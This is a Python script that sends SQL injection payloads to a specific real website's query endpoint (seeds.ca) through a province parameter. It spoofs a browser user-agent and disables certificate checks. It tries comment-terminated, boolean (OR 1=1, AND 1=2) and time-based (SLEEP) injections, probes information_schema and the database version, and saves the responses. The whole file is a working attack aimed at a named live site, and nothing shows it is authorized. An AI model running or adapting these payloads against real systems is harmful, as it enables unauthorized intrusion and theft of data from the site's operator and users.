import json,sys,time,requests
requests.packages.urllib3.disable_warnings()
sl=sys.argv[1] if len(sys.argv)>1 else "I"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
S=requests.Session(); S.headers.update({"User-Agent":UA,"Accept":"application/json,*/*"})
B="https://seeds.ca/app/q/index.php"
def log(*a): print(*a,flush=True)
def call(qcmd,extra,timeout=40):
    d={"qcmd":qcmd,"qfmt":"json"}; d.update(extra)
    t=time.time()
    try: r=S.post(B,data=d,timeout=timeout,verify=False)
    except Exception as e: return {"err":str(e)[:100]}
    dt=time.time()-t
    return {"s":r.status_code,"len":len(r.text),"dt":round(dt,2),"body":r.text[:1500]}
T={
 "I":[("baseON",{"sProvinces":"ON"}),
      ("cmtON",{"sProvinces":"ON'))#"}),
      ("allOR",{"sProvinces":"ON')) OR 1=1#"}),
      ("noneAND",{"sProvinces":"ON')) AND 1=2#"}),
     ],
 "J":[("time2",{"sProvinces":"ON')) AND SLEEP(2)#"}),
      ("time0",{"sProvinces":"ON')) AND 1=1#"}),
      ("tblq",{"sProvinces":"ON')) AND (SELECT COUNT(*) FROM information_schema.tables)>0#"}),
      ("vlen",{"sProvinces":"ON')) AND length(version())>1#"}),
     ],
}
out={"slice":sl,"res":{}}
for tag,extra in T[sl]:
    rec=call("srcSources",extra); out["res"][tag]=rec
    log("REQ",tag,rec.get("s"),rec.get("len"),"dt=",rec.get("dt"),"|",(rec.get("body") or rec.get("err"))[:120].replace("\n"," "))
json.dump(out,open("seeds6_out_%s.json"%sl,"w"),indent=1); log("DONE")
